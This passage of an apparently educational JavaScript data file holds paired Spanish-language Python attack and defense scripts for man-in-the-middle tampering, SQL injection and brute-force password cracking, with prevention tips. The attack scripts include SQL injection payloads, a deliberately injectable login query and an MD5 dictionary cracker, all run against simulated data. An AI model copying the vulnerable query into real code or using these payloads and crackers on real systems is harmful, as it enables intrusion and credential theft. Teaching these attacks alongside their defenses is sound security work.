            print(f"  Monto original: \${monto_original} → Monto modificado: $1000")
            print(f"  Cuenta destino cambiada a cuenta del atacante")
            print(f"  Nuevo hash: {mensaje_modificado.hash_integridad}")

            self.mensajes_modificados.append(mensaje_modificado)
            return mensaje_modificado

        return mensaje

def simular_comunicacion_segura():
    print("=== SIMULACIÓN DE ATAQUE MAN-IN-THE-MIDDLE ===")
    print("Escenario: Transferencia bancaria interceptada\\n")

    # Actores
    cliente = "ALICE (cliente)"
    servidor = "BANCO_SERVER"

    # Atacante en el medio
    atacante = AtacanteIntermedio("EVE (atacante)")

    print("[*] ALICE intenta transferir dinero a su amigo BOB...")
    time.sleep(0.5)

    # Mensaje original de ALICE
    mensaje_original = MensajeRed(
        origen=cliente,
        destino=servidor,
        contenido={
            'tipo': 'transferencia',
            'monto': 100,
            'cuenta_origen': 'ALICE-001',
            'cuenta_destino': 'BOB-002',
            'descripcion': 'Pago de alquiler'
        }
    )

    print(f"\\n[ALICE] Enviando transferencia:")
    print(f"  Monto: $100 → Cuenta: BOB-002")
    time.sleep(0.5)

    # EVE intercepta el mensaje
    print("\\n[*] EVE intercepta el tráfico de red (ARP Spoofing activo)...")
    time.sleep(0.5)
    mensaje_interceptado = atacante.interceptar(mensaje_original)

    # EVE modifica el mensaje
    print("\\n[*] EVE modifica el mensaje antes de reenviarlo...")
    time.sleep(0.5)
    mensaje_modificado = atacante.modificar_transferencia(mensaje_interceptado)

    # Servidor recibe mensaje modificado
    print(f"\\n[BANCO] Mensaje recibido:")
    print(f"  Monto: \${mensaje_modificado.contenido['monto']}")
    print(f"  Cuenta destino: {mensaje_modificado.contenido['cuenta_destino']}")
    print("  [!] Transacción procesada (sin verificación de integridad)")

    print(f"\\n[RESULTADO] ALICE transfirió \${mensaje_original.contenido['monto']}")
    print(f"  Pero el banco recibió: \${mensaje_modificado.contenido['monto']}")
    print(f"  Y lo envió a la cuenta de EVE (el atacante)")

    print(f"\\nMensajes interceptados: {len(atacante.mensajes_interceptados)}")
    print(f"Mensajes modificados: {len(atacante.mensajes_modificados)}")

if __name__ == "__main__":
    simular_comunicacion_segura()`,
    defenseCode: `# defensa_mitm.py
# Defensa contra MitM: TLS, verificación de certificados y HMAC

import hashlib
import hmac
import time
import secrets
from datetime import datetime

class CanalSeguro:
    def __init__(self, clave_compartida: bytes = None):
        # Clave compartida pre-establecida (en TLS real se negocia con DH)
        self.clave = clave_compartida or secrets.token_bytes(32)
        self.mensajes_verificados = 0
        self.mensajes_rechazados = 0

    def firmar_mensaje(self, contenido: dict) -> dict:
        """Firma el mensaje con HMAC-SHA256"""
        datos_str = str(sorted(contenido.items()))
        firma = hmac.new(
            self.clave,
            datos_str.encode(),
            hashlib.sha256
        ).hexdigest()

        return {
            **contenido,
            '_firma': firma,
            '_timestamp': datetime.now().isoformat()
        }

    def verificar_mensaje(self, mensaje_firmado: dict) -> tuple:
        """Verifica la integridad del mensaje"""
        firma_recibida = mensaje_firmado.get('_firma', '')
        timestamp = mensaje_firmado.get('_timestamp', '')

        # Extraer contenido sin la firma
        contenido = {k: v for k, v in mensaje_firmado.items()
                    if not k.startswith('_')}

        # Recalcular firma esperada
        datos_str = str(sorted(contenido.items()))
        firma_esperada = hmac.new(
            self.clave,
            datos_str.encode(),
            hashlib.sha256
        ).hexdigest()

        # Comparación segura (resistente a timing attacks)
        es_valida = hmac.compare_digest(firma_recibida, firma_esperada)

        if es_valida:
            self.mensajes_verificados += 1
            return True, "Integridad verificada"
        else:
            self.mensajes_rechazados += 1
            return False, "FIRMA INVÁLIDA — Mensaje posiblemente modificado"

def demostrar_defensa():
    print("=== DEFENSA CONTRA MAN-IN-THE-MIDDLE ===")
    print("Usando HMAC-SHA256 para verificación de integridad\\n")

    canal = CanalSeguro()
    print(f"[*] Canal seguro establecido")
    print(f"[*] Clave HMAC: {canal.clave.hex()[:16]}... (secreta, nunca transmitida)\\n")

    # Escenario 1: Mensaje legítimo
    print("--- Escenario 1: Transferencia legítima ---")
    transferencia = {
        'tipo': 'transferencia',
        'monto': 100,
        'cuenta_destino': 'BOB-002'
    }

    mensaje_firmado = canal.firmar_mensaje(transferencia)
    print(f"[ALICE] Firmando mensaje: monto=$100 → cuenta=BOB-002")
    print(f"[ALICE] Firma HMAC: {mensaje_firmado['_firma'][:20]}...")
    time.sleep(0.5)

    valido, msg = canal.verificar_mensaje(mensaje_firmado)
    print(f"[BANCO] Verificando firma...")
    print(f"[BANCO] Resultado: {msg}")
    print(f"[BANCO] Procesando transferencia de $100 a BOB-002 ✓")

    time.sleep(0.5)

    # Escenario 2: Mensaje modificado por MitM
    print("\\n--- Escenario 2: EVE intenta modificar el mensaje ---")
    mensaje_modificado = {**mensaje_firmado}
    mensaje_modificado['monto'] = 1000
    mensaje_modificado['cuenta_destino'] = 'EVE-ATACANTE'

    print(f"[EVE] Modificando: monto=100 → 1000, cuenta → EVA-ATACANTE")
    time.sleep(0.5)

    valido, msg = canal.verificar_mensaje(mensaje_modificado)
    print(f"[BANCO] Verificando firma del mensaje recibido...")
    print(f"[BANCO] Resultado: {msg}")

    if not valido:
        print(f"[BANCO] Transacción RECHAZADA — Integridad comprometida")
        print(f"[BANCO] Alertando al equipo de seguridad...")
        print(f"[BANCO] Sesión terminada con IP sospechosa")

    print(f"\\n=== RESUMEN ===")
    print(f"Mensajes verificados exitosamente: {canal.mensajes_verificados}")
    print(f"Mensajes rechazados (manipulados): {canal.mensajes_rechazados}")
    print(f"\\n[OK] Canal seguro protegió la transacción")
    print(f"[OK] Ataque MitM detectado y bloqueado")

if __name__ == "__main__":
    demostrar_defensa()`,
    diagramSteps: [
      { label: 'Cliente envía mensaje', type: 'victim' },
      { label: 'Atacante intercepta (ARP spoofing)', type: 'attacker' },
      { label: 'Mensaje leído y modificado', type: 'payload' },
      { label: 'Mensaje falso enviado al servidor', type: 'attacker' },
      { label: 'Servidor procesa datos alterados', type: 'neutral' },
      { label: 'Transacción comprometida', type: 'outcome-bad' },
    ],
  },
  {
    id: 'sqli',
    name: 'SQL Injection',
    subtitle: 'Inyección en base de datos',
    severity: 'critical',
    securityScore: 69,
    description:
      'La inyección SQL ocurre cuando un atacante inserta código SQL malicioso en campos de entrada de una aplicación. Si la aplicación concatena directamente la entrada del usuario en las queries, el atacante puede leer, modificar o eliminar datos de la base de datos, bypassear autenticación o ejecutar comandos del sistema operativo.',
    facts: [
      'SQL Injection es la vulnerabilidad #3 en el OWASP Top 10 2021.',
      'El 65% de los sitios web vulnerables tienen al menos una vulnerabilidad SQLi.',
      'Un ataque SQLi básico puede ejecutarse en menos de 30 segundos con herramientas como sqlmap.',
      'La brecha de datos de Heartland Payment (134M tarjetas) fue causada por SQLi.',
    ],
    preventionTips: [
      'Usar siempre consultas parametrizadas (prepared statements) sin excepción.',
      'Implementar un ORM que maneje la seguridad de queries automáticamente.',
      'Validar y sanitizar toda entrada del usuario antes de procesarla.',
      'Aplicar principio de mínimo privilegio en la cuenta de base de datos.',
    ],
    attackCode: `# sqli_simulado.py
# ADVERTENCIA: Solo con fines educativos en entorno aislado

import sqlite3
import os

# Base de datos simulada
USUARIOS_DB = [
    (1, 'admin', 'admin@empresa.com', 'SuperSecret123!', 'administrador'),
    (2, 'juan.garcia', 'juan@empresa.com', 'MiPass456', 'usuario'),
    (3, 'maria.lopez', 'maria@empresa.com', 'Contraseña789', 'usuario'),
    (4, 'carlos.ruiz', 'carlos@empresa.com', 'Pass2024!', 'moderador'),
    (5, 'ana.martinez', 'ana@empresa.com', 'Segura!2023', 'usuario'),
]

def inicializar_base_datos():
    """Crea la base de datos con datos de prueba"""
    conn = sqlite3.connect(':memory:')
    cursor = conn.cursor()

    cursor.execute("""
        CREATE TABLE usuarios (
            id INTEGER PRIMARY KEY,
            username TEXT,
            email TEXT,
            password TEXT,
            rol TEXT
        )
    """)

    cursor.executemany(
        "INSERT INTO usuarios VALUES (?, ?, ?, ?, ?)",
        USUARIOS_DB
    )
    conn.commit()
    return conn

def login_vulnerable(conn, username: str, password: str):
    """
    FUNCIÓN VULNERABLE: concatena directamente la entrada del usuario
    Esta es exactamente la forma INCORRECTA de hacer queries
    """
    cursor = conn.cursor()

    # VULNERABLE: concatenación directa sin sanitizar
    query = f"SELECT * FROM usuarios WHERE username = '{username}' AND password = '{password}'"

    print(f"\\nQuery ejecutada:")
    print(f"  {query}")

    try:
        cursor.execute(query)
        resultado = cursor.fetchall()
        return resultado
    except sqlite3.Error as e:
        print(f"Error SQL: {e}")
        return []

def demostrar_sqli(conn):
    print("=== DEMOSTRACIÓN DE SQL INJECTION ===\\n")

    # Intento 1: Login normal (falla)
    print("[*] Intento 1: Credenciales incorrectas")
    resultado = login_vulnerable(conn, "atacante", "clavefalsa")
    print(f"Resultado: {'Acceso concedido' if resultado else 'Acceso denegado'}\\n")

    # Intento 2: SQL Injection básica - bypass de autenticación
    print("[*] Intento 2: SQL Injection — Bypass de autenticación")
    payload = "' OR '1'='1"
    resultado = login_vulnerable(conn, payload, payload)
    if resultado:
        print(f"[!] ACCESO CONCEDIDO — {len(resultado)} usuarios expuestos:")
        for fila in resultado:
            print(f"    ID:{fila[0]} | {fila[1]} | {fila[2]} | Pass:{fila[3]} | Rol:{fila[4]}")

    # Intento 3: Extraer datos con UNION
    print("\\n[*] Intento 3: SQL Injection — Extracción con UNION")
    payload_union = "' UNION SELECT id, username, email, password, rol FROM usuarios--"
    resultado = login_vulnerable(conn, payload_union, "cualquier_cosa")
    if resultado:
        print(f"[!] TABLA DE USUARIOS COMPLETA EXPUESTA:")
        print(f"{'ID':<5} {'Usuario':<15} {'Email':<25} {'Contraseña':<20} {'Rol':<12}")
        print("-" * 80)
        for fila in resultado:
            print(f"{fila[0]:<5} {fila[1]:<15} {fila[2]:<25} {fila[3]:<20} {fila[4]:<12}")

if __name__ == "__main__":
    conn = inicializar_base_datos()
    demostrar_sqli(conn)
    conn.close()`,
    defenseCode: `# sqli_defensa.py
# Defensa contra SQL Injection: Prepared Statements

import sqlite3
import re
import html

USUARIOS_DB = [
    (1, 'admin', 'admin@empresa.com', 'SuperSecret123!', 'administrador'),
    (2, 'juan.garcia', 'juan@empresa.com', 'MiPass456', 'usuario'),
    (3, 'maria.lopez', 'maria@empresa.com', 'Contraseña789', 'usuario'),
]

def inicializar_base_datos():
    conn = sqlite3.connect(':memory:')
    cursor = conn.cursor()
    cursor.execute("""
        CREATE TABLE usuarios (
            id INTEGER PRIMARY KEY, username TEXT,
            email TEXT, password TEXT, rol TEXT
        )
    """)
    cursor.executemany("INSERT INTO usuarios VALUES (?, ?, ?, ?, ?)", USUARIOS_DB)
    conn.commit()
    return conn

def validar_username(username: str) -> tuple:
    """Valida el formato del username antes de usarlo"""
    if len(username) > 50:
        return False, "Username demasiado largo"
    if not re.match(r'^[a-zA-Z0-9._@-]+$', username):
        return False, "Caracteres no permitidos en username"
    return True, "OK"

def login_seguro(conn, username: str, password: str):
    """
    FUNCIÓN SEGURA: usa prepared statements (consultas parametrizadas)
    El driver de la base de datos separa código SQL de datos
    """
    # Paso 1: Validación de entrada
    es_valido, mensaje = validar_username(username)
    if not es_valido:
        print(f"[VALIDACIÓN] Entrada rechazada: {mensaje}")
        return []

    cursor = conn.cursor()

    # SEGURO: parámetros como '?' separados del SQL
    # El driver maneja el escape automáticamente
    query = "SELECT id, username, email, rol FROM usuarios WHERE username = ? AND password = ?"

    print(f"\\nQuery parametrizada:")
    print(f"  {query}")
    print(f"  Parámetros: ('{username}', '***')")
    print(f"  [INFO] Los parámetros son datos, NUNCA se interpretan como SQL")

    cursor.execute(query, (username, password))
    return cursor.fetchall()

def demostrar_defensa(conn):
    print("=== DEMOSTRACIÓN DE DEFENSA CONTRA SQLi ===\\n")

    # Intento 1: Login legítimo
    print("[*] Intento 1: Credenciales correctas")
    resultado = login_seguro(conn, "admin", "SuperSecret123!")
    if resultado:
        print(f"[OK] Acceso concedido: {resultado[0][1]} (rol: {resultado[0][3]})")

    # Intento 2: SQL Injection (bloqueada)
    print("\\n[*] Intento 2: SQL Injection — ' OR '1'='1")
    resultado = login_seguro(conn, "' OR '1'='1", "' OR '1'='1")
    print(f"[OK] Resultado: {'Acceso concedido' if resultado else 'Acceso denegado — Ataque neutralizado'}")

    # Intento 3: UNION injection (bloqueada)
    print("\\n[*] Intento 3: UNION Injection")
    resultado = login_seguro(conn, "' UNION SELECT * FROM usuarios--", "x")
    print(f"[OK] Resultado: {'Acceso concedido' if resultado else 'Acceso denegado — Ataque neutralizado'}")

    print("\\n=== ¿POR QUÉ FUNCIONA? ===")
    print("Los prepared statements separan ESTRUCTURA SQL de DATOS:")
    print("  SQL:   SELECT * FROM usuarios WHERE username = ?")
    print("  Dato:  ' OR '1'='1")
    print("  El driver envía ambos por separado a la BD")
    print("  La BD trata el dato como texto, NUNCA como SQL")
    print("\\n[OK] Ningún intento de inyección tuvo éxito")

if __name__ == "__main__":
    conn = inicializar_base_datos()
    demostrar_defensa(conn)
    conn.close()`,
    diagramSteps: [
      { label: 'Formulario de login', type: 'victim' },
      { label: "Payload: ' OR '1'='1", type: 'attacker' },
      { label: 'Query SQL concatenada', type: 'payload' },
      { label: 'Base de datos ejecuta', type: 'neutral' },
      { label: 'Todos los registros expuestos', type: 'outcome-bad' },
    ],
  },
  {
    id: 'bruteforce',
    name: 'Fuerza Bruta',
    subtitle: 'Adivinanza sistemática',
    severity: 'medium',
    securityScore: 88,
    description:
      'Un ataque de fuerza bruta prueba sistemáticamente todas las combinaciones posibles de contraseñas hasta encontrar la correcta. Con contraseñas débiles o cortas, un atacante puede lograrlo en segundos. Las variantes incluyen ataques de diccionario (listas de palabras comunes) y ataques híbridos. La defensa principal es el bloqueo de cuenta tras múltiples intentos fallidos.',
    facts: [
      'El 80% de las brechas de seguridad involucran contraseñas débiles o robadas.',
      'Una contraseña de 8 caracteres puede crackearse en menos de 1 hora con GPUs modernas.',
      'La contraseña más común del mundo sigue siendo "123456".',
      'Agregar un carácter a una contraseña multiplica el tiempo de crackeo por el tamaño del charset.',
    ],
    preventionTips: [
      'Bloquear la cuenta después de 3-5 intentos fallidos con tiempo de espera progresivo.',
      'Usar contraseñas largas (16+ caracteres) con combinación de tipos de caracteres.',
      'Implementar autenticación multifactor (MFA) como segunda línea de defensa.',
      'Usar un administrador de contraseñas para generar y almacenar claves únicas.',
    ],
    attackCode: `# fuerza_bruta_simulado.py
# ADVERTENCIA: Solo con fines educativos en entorno aislado

import time
import hashlib
import itertools
import string

# Contraseña objetivo (en producción solo tendríamos el hash)
CONTRASENA_OBJETIVO = "abc123"
HASH_OBJETIVO = hashlib.md5(CONTRASENA_OBJETIVO.encode()).hexdigest()

# Diccionario de contraseñas comunes
DICCIONARIO_COMUNES = [
    "123456", "password", "12345678", "qwerty", "abc123",
    "monkey", "1234567", "letmein", "trustno1", "dragon",
    "baseball", "iloveyou", "master", "sunshine", "ashley",
    "bailey", "passw0rd", "shadow", "123123", "654321",
    "superman", "qazwsx", "michael", "football", "password1",
]

def verificar_contrasena(intento: str, hash_objetivo: str) -> bool:
    """Verifica si el intento coincide con el hash objetivo"""
    hash_intento = hashlib.md5(intento.encode()).hexdigest()
    return hash_intento == hash_objetivo

def ataque_diccionario(hash_objetivo: str) -> tuple:
    """Prueba una lista de contraseñas comunes"""
    print("=== ATAQUE DE DICCIONARIO ===")
    print(f"Hash objetivo: {hash_objetivo}")
    print(f"Probando {len(DICCIONARIO_COMUNES)} contraseñas comunes...\\n")

    inicio = time.time()

    for i, contrasena in enumerate(DICCIONARIO_COMUNES, 1):
        time.sleep(0.15)  # Simular tiempo de cómputo
        print(f"[INTENTO {i:03d}] Probando: {contrasena:<15} | ", end="")

        if verificar_contrasena(contrasena, hash_objetivo):
            tiempo = time.time() - inicio
            print(f"✓ ¡ENCONTRADA!")
            print(f"\\n[!] CONTRASEÑA ENCONTRADA: '{contrasena}'")
            print(f"[*] Intentos necesarios: {i}")
            print(f"[*] Tiempo total: {tiempo:.2f}s")
            return contrasena, i, tiempo
        else:
            print("✗")

    return None, len(DICCIONARIO_COMUNES), time.time() - inicio

def ataque_fuerza_bruta_corta(hash_objetivo: str, max_longitud: int = 4):
    """Prueba todas las combinaciones de letras y números"""
    print(f"\\n=== FUERZA BRUTA (longitud 1-{max_longitud}) ===")
    charset = string.ascii_lowercase + string.digits
    print(f"Charset: '{charset}'")
    print(f"Combinaciones posibles: {sum(len(charset)**i for i in range(1, max_longitud+1)):,}\\n")

    intentos = 0
    inicio = time.time()

    for longitud in range(1, max_longitud + 1):
        for combo in itertools.product(charset, repeat=longitud):
            intento = ''.join(combo)
            intentos += 1

            if verificar_contrasena(intento, hash_objetivo):
                tiempo = time.time() - inicio
                print(f"[!] CONTRASEÑA ENCONTRADA: '{intento}'")
                print(f"[*] Intentos: {intentos:,}")
                print(f"[*] Tiempo: {tiempo:.2f}s")
                return intento, intentos, tiempo

            if intentos % 10000 == 0:
                print(f"[*] Progreso: {intentos:,} intentos — Último: {intento}")

    return None, intentos, time.time() - inicio

if __name__ == "__main__":
    print(f"Objetivo: contraseña con hash MD5 {HASH_OBJETIVO[:16]}...\\n")

    resultado, intentos, tiempo = ataque_diccionario(HASH_OBJETIVO)

    if not resultado:
        print("\\nNo encontrada en diccionario. Iniciando fuerza bruta...")
        resultado, intentos, tiempo = ataque_fuerza_bruta_corta(HASH_OBJETIVO)`,
    defenseCode: `# defensa_fuerza_bruta.py
# Defensa: Account lockout + delays progresivos + logging

import time
import hashlib
import secrets
from datetime import datetime, timedelta
from collections import defaultdict

class SistemaAutenticacionSeguro:
    MAX_INTENTOS = 3
    TIEMPO_BLOQUEO_BASE = 30  # segundos

    def __init__(self):
        # En producción: bcrypt/argon2, no MD5
        self.usuarios = {
            'admin': self._hash_seguro('adminpass'),
            'usuario1': self._hash_seguro('abc123'),
        }
        self.intentos_fallidos = defaultdict(int)
        self.tiempo_bloqueo = {}
        self.log_eventos = []

    def _hash_seguro(self, contrasena: str) -> str:
        """En producción usar bcrypt o argon2"""
        salt = "salt_seguro_unico"  # En prod: salt aleatorio por usuario
        return hashlib.sha256(f"{salt}{contrasena}".encode()).hexdigest()

    def _esta_bloqueado(self, username: str) -> tuple:
        if username in self.tiempo_bloqueo:
            tiempo_restante = self.tiempo_bloqueo[username] - datetime.now()
            if tiempo_restante.total_seconds() > 0:
                return True, int(tiempo_restante.total_seconds())
            else:
                del self.tiempo_bloqueo[username]
                self.intentos_fallidos[username] = 0
        return False, 0

    def _registrar_evento(self, tipo: str, username: str, detalle: str):
        evento = {
            'timestamp': datetime.now().strftime('%H:%M:%S'),
            'tipo': tipo,
            'usuario': username,
            'detalle': detalle
        }
        self.log_eventos.append(evento)
        print(f"[LOG {evento['timestamp']}] {tipo} | Usuario: {username} | {detalle}")

    def autenticar(self, username: str, contrasena: str) -> dict:
        # Verificar bloqueo
        bloqueado, segundos = self._esta_bloqueado(username)
        if bloqueado:
            self._registrar_evento('BLOQUEADO', username,
                                   f"Cuenta bloqueada. Tiempo restante: {segundos}s")
            return {'exito': False, 'razon': 'bloqueado', 'tiempo_restante': segundos}

        # Delay anti-timing attack (tiempo constante)
        time.sleep(0.1)

        if username not in self.usuarios:
            self._registrar_evento('USUARIO_NO_EXISTE', username, 'Intento con usuario inválido')
            return {'exito': False, 'razon': 'credenciales_invalidas'}

        hash_ingresado = self._hash_seguro(contrasena)

        if not secrets.compare_digest(self.usuarios[username], hash_ingresado):
            self.intentos_fallidos[username] += 1
            intentos = self.intentos_fallidos[username]

            if intentos >= self.MAX_INTENTOS:
                # Bloqueo exponencial
                multiplicador = 2 ** (intentos - self.MAX_INTENTOS)
                duracion = min(self.TIEMPO_BLOQUEO_BASE * multiplicador, 3600)
                self.tiempo_bloqueo[username] = datetime.now() + timedelta(seconds=duracion)
                self._registrar_evento('CUENTA_BLOQUEADA', username,
                                       f"Bloqueada por {duracion}s tras {intentos} intentos")
                return {'exito': False, 'razon': 'bloqueado', 'tiempo_restante': duracion}

            restantes = self.MAX_INTENTOS - intentos
            self._registrar_evento('INTENTO_FALLIDO', username,
                                   f"Intento {intentos}/{self.MAX_INTENTOS}. Restantes: {restantes}")
            return {'exito': False, 'razon': 'credenciales_invalidas', 'intentos_restantes': restantes}

        # Éxito
        self.intentos_fallidos[username] = 0
        self._registrar_evento('LOGIN_EXITOSO', username, 'Autenticación correcta')
        return {'exito': True, 'usuario': username}

def demostrar_defensa():
    print("=== SISTEMA DE DEFENSA CONTRA FUERZA BRUTA ===\\n")
    sistema = SistemaAutenticacionSeguro()

    intentos = [
        ("usuario1", "123456"),
        ("usuario1", "password"),
        ("usuario1", "qwerty"),
        ("usuario1", "abc123"),  # Contraseña correcta, pero cuenta bloqueada
        ("usuario1", "abc123"),  # Sigue bloqueada
    ]

    for username, contrasena in intentos:
        print(f"\\n[>] Intentando: {username} / {contrasena}")
        resultado = sistema.autenticar(username, contrasena)

        if resultado['exito']:
            print(f"[OK] Acceso concedido")
        elif resultado['razon'] == 'bloqueado':
            print(f"[BLOQUEADO] Cuenta bloqueada por {resultado.get('tiempo_restante', '?')}s")
        else:
            print(f"[DENEGADO] Credenciales inválidas. "
                  f"Intentos restantes: {resultado.get('intentos_restantes', 0)}")

        time.sleep(0.2)

    print("\\n[OK] Sistema de bloqueo funcionando correctamente")

if __name__ == "__main__":
    demostrar_defensa()`,
    diagramSteps: [
      { label: 'Formulario de login', type: 'victim' },
      { label: 'Generador de contraseñas', type: 'attacker' },
      { label: 'Intento 1: 123456 ✗', type: 'neutral' },
      { label: 'Intento 2: password ✗', type: 'neutral' },
      { label: 'Intento N: abc123 ✓', type: 'payload' },
      { label: 'Acceso no autorizado', type: 'outcome-bad' },
    ],
  },
];

export const getAttackById = (id) => ATTACKS.find((a) => a.id === id);
